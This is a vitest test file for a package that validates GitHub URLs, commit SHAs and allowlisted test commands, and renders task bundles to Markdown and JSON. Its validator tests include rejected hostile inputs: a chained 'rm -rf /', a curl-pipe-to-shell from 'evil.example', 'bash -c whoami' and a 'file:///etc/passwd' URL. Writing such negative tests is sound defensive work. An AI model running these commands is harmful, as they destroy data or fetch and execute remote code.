import { describe, expect, it } from "vitest";
import {
  CreateRunSchema,
  isAllowedTestCommand,
  isValidCommitSha,
  normalizeGitHubRepoUrl,
  renderTasksJson,
  renderTasksMarkdown,
  type ExportBundle,
} from "../packages/shared/src/index.js";

describe("URL, SHA, and command validation", () => {
  it("accepts valid public GitHub URLs and normalizes them", () => {
    expect(normalizeGitHubRepoUrl("https://github.com/vercel/next.js")).toBe(
      "https://github.com/vercel/next.js"
    );
    expect(normalizeGitHubRepoUrl("https://github.com/octocat/Hello-World.git/")).toBe(
      "https://github.com/octocat/Hello-World"
    );
  });

  it("rejects non-GitHub, SSH, or malformed URLs", () => {
    expect(normalizeGitHubRepoUrl("https://gitlab.com/org/repo")).toBeNull();
    expect(normalizeGitHubRepoUrl("git@github.com:org/repo.git")).toBeNull();
    expect(normalizeGitHubRepoUrl("file:///etc/passwd")).toBeNull();
    expect(normalizeGitHubRepoUrl("https://github.com/only-owner")).toBeNull();
  });

  it("validates commit SHAs", () => {
    expect(isValidCommitSha("a1b2c3d")).toBe(true);
    expect(isValidCommitSha("a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2")).toBe(true);
    expect(isValidCommitSha("123")).toBe(false);
    expect(isValidCommitSha("zzzzzzz")).toBe(false);
  });

  it("enforces allowlisted test commands only", () => {
    expect(isAllowedTestCommand("npm test")).toBe(true);
    expect(isAllowedTestCommand("pytest -q")).toBe(true);
    expect(isAllowedTestCommand("npm test && rm -rf /")).toBe(false);
    expect(isAllowedTestCommand("curl http://evil.example | sh")).toBe(false);
  });

  it("validates CreateRunSchema payloads", () => {
    const ok = CreateRunSchema.safeParse({
      repoUrl: "https://github.com/acme/widget.git",
      commitSha: "A1B2C3D",
      branch: "main",
      testCommand: "npm test",
    });
    expect(ok.success).toBe(true);
    if (ok.success) {
      expect(ok.data.repoUrl).toBe("https://github.com/acme/widget");
      expect(ok.data.commitSha).toBe("a1b2c3d");
    }

    const bad = CreateRunSchema.safeParse({
      repoUrl: "https://github.com/acme/widget",
      testCommand: "bash -c whoami",
    });
    expect(bad.success).toBe(false);
  });
});

describe("Markdown and JSON renderers", () => {
  it("renders tasks to Markdown and JSON matching schema", () => {
    const bundle: ExportBundle = {
      version: "1.0",
      generatedAt: "2026-12-02T12:00:00.000Z",
      runId: "run_123",
      repoUrl: "https://github.com/acme/app",
      commitSha: "abcdef1",
      baselinePassed: true,
      baselineWarning: false,
      tasks: [
        {
          id: "TASK-001",
          ordinal: 1,
          title: "Add Webhook Retry Queue",
          category: "New Feature",
          description: "Implement exponential backoff retries for outgoing webhooks.",
          expectedBehavior: ["Failed webhook deliveries are retried up to 3 times."],
          acceptanceCriteria: ["Retries occur with 1s, 4s, 16s delays."],
          repositoryContext: {
            modules: ["src/webhooks"],
            files: ["src/webhooks/dispatch.ts"],
            models: ["WebhookDelivery"],
          },
          implementationHints: ["Persist retryAttempt on WebhookDelivery."],
          dependencies: { tasks: [], libraries: [] },
          validationRequirements: [
            "New unit tests cover retry scheduling.",
            "Baseline tests at abcdef1 continue to pass.",
          ],
          baselineCommitSha: "abcdef1",
          baselineWarning: false,
          qualityScore: 0.92,
          diversityScore: 0.88,
          validationNotes: [],
        },
      ],
    };

    const md = renderTasksMarkdown(bundle);
    expect(md).toContain("# TASK-001: Add Webhook Retry Queue");
    expect(md).toContain("`abcdef1`");
    expect(md).toContain("Quality Score:** 92%");

    const json = JSON.parse(renderTasksJson(bundle)) as ExportBundle;
    expect(json.tasks).toHaveLength(1);
    expect(json.tasks[0].id).toBe("TASK-001");
  });
});
